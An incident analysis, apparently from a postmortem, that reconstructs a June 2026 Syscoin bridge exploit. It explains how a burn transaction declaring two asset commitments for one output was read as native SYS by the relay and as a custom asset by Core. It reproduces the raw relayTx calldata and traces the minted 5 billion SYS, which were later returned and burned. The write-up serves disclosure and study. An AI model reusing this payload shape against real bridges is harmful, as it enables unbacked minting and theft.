Syscoin — proof of concept

No exploit code was published. Syscoin published the transaction trail itself, and the relay transaction carries
the burn payload as calldata, so the proof of concept can be read directly off-chain: one burn transaction whose
OP_RETURN contains two asset commitments for the same output index, submitted through the on-chain relay with a
valid SPV proof.

Probe (asset 3, "TEST") — the attacker first confirmed the custom-asset path worked, bridging 1,000 TEST into
UTXO asset 3. That output was never spent.

The burn transaction (UTXO side)

  tx       d3f706df0a783cd2c9f19066f69203e614d1915ab041a48a43eb85b286990be1
  shape    a version-141 "allocation burn to NEVM" transaction whose OP_RETURN payload declares two asset
           commitments for a single output index:
             assetGuid = 123456  (native SYS/SYSX), amount = 5,000,000,000 SYS
             assetGuid = 4       (attacker's TEST2), same output index, same amount
  Core     LoadAssets() assigns vout[nOut].assetInfo from each commitment in turn; the later one wins, so the
           node treats the output as asset 4 (src.md §2)
  relay    parseFirstAssetCommitmentInTx() reads commitment 0 only and returns assetGuid 123456 (src.md §1)

The relay transaction (NEVM side)

  0x0021cc76a64e69eb81ec2c9a0aded3285d5cc372acd6f62a103fee3cfe0a7868
  2026-06-07 08:19:43 UTC · NEVM block 934,686 · status ok · gas used 98,734
  from  0x71b216BD593c215CF3D1617718E3649087554769
  to    0xd714E7915362FF89388025F584726E6dF26D20f9 (SyscoinRelay, verified)
  call  relayTx(uint64 _blockNumber, bytes _txBytes, uint256 _txIndex, uint256[] _txSiblings,
                bytes _syscoinBlockHeader)
          _blockNumber        934649
          _txIndex            1
          _txSiblings         [73714514052439700412625321547943773676370888423519668612454593577310493601830]
          _syscoinBlockHeader 0x800110209327ffdfaa9bf9af2b9417a838e6391388d4d7a0374839accb28cd82ac00ff40
                              ecbc1f60bb7028559dfb55ac948841d6b3a18b0f1b21feb271787e137351fc67d017256aeb0b12
                              170000000000000000000000
          _txBytes            0x8d000000021c20c6f72930a91983304748f2d4ac2afdaa24caccecaade2ef164dd0b4e
                              b2360000000000fdffffffe7723d25853300be42aa3c4cbed44f7184a9598a3d2e6a7edd
                              6c570e50bd81f10000000000fdffffff02aca4ed902e0000001600144773f668af479ce0a8
                              d8ba5b77e669a732e1029000000000000000002a6a280286c340010191cf96e300040101
                              91cf96e3001471b216bd593c215cf3d1617718e364908755476900000000

  _txBytes is the burn transaction: first byte 0x8d = 141, the version the relay accepts
  (SYSCOIN_TX_VERSION_ALLOCATION_BURN_TO_NEVM), two inputs, two outputs, and an OP_RETURN at output index 1 that
  opens with 6a 28 (OP_RETURN, 40-byte push) and carries the asset allocation records. Per Syscoin's postmortem
  those records name two asset commitments for the same output — native assetGuid 123456 and the attacker's
  custom assetGuid 4 — which is exactly the shape Core resolves one way and the relay another (src.md §1-2).
  The call succeeded (status ok, no revert), so the SPV proof passed verification: the header hash matched the
  SYSBLOCKHASH precompile result and the transaction's merkle branch was correct. Nothing about the burn is
  forged — only its meaning is ambiguous.

Result

  SyscoinVaultManager.processTransaction(txHash, 5,000,000,000 SYS, destination, assetGuid = 123456) released
  native SYS to sys1qgaelv690g7wwp2xchfdh0enf5uewzq5sm9wvcw with no corresponding burn on NEVM.

  a5b422abbbd89c8e316d1990f696e030d610cb527001ff97524f5317e87fa184   initial 5B SYS output
  ba6798fac98eaf95f18e4622a6d46b5d8547f75d3912ed3665ee2e12537d5ff4   spend of the full balance
  31e12b0dcd9aeffa12e596e0b16d75ce161667104c7e511bfafe67195117113c   split into two outputs
       sys1q2k482wnachkgky4lw60973p4vcf7xlh9kzpv33  ~4,000,000,000 SYS
       sys1qx6jjkq89sdaxftfgre3m0nv7vjfd4jeakg5t38  ~1,000,000,000 SYS

  At the 2026-06-07 close of $0.00171187 per SYS, the minted supply was worth ~$8.56M; circulating supply
  (~891M SYS) was inflated 568% in one transaction.

Recovery

  The attacker returned all 5,000,000,000 SYS to the official recovery address sys1qdytsq5am9a7y6hweenl925g3y
  xtlrvl9fls0yg:
      ce9671d1e5d1fa4d7090828f92712c830aef7ecb87e31f59c4fab7baf7a8fc9d
      e079e10ceae81d30ce64e5469acde64a8c7f4705771e4d6eceabecbcb100debd
  Syscoin then burned the returned coins to a standard OP_RETURN, removing them from the spendable supply:
      698d5def75199af083c5957029b267e412463b059a29368edd2b5f41eddafd36

  Realised loss: none, after return and burn. What did not come back: trust in the bridge, which stayed paused,
  and the token's price.
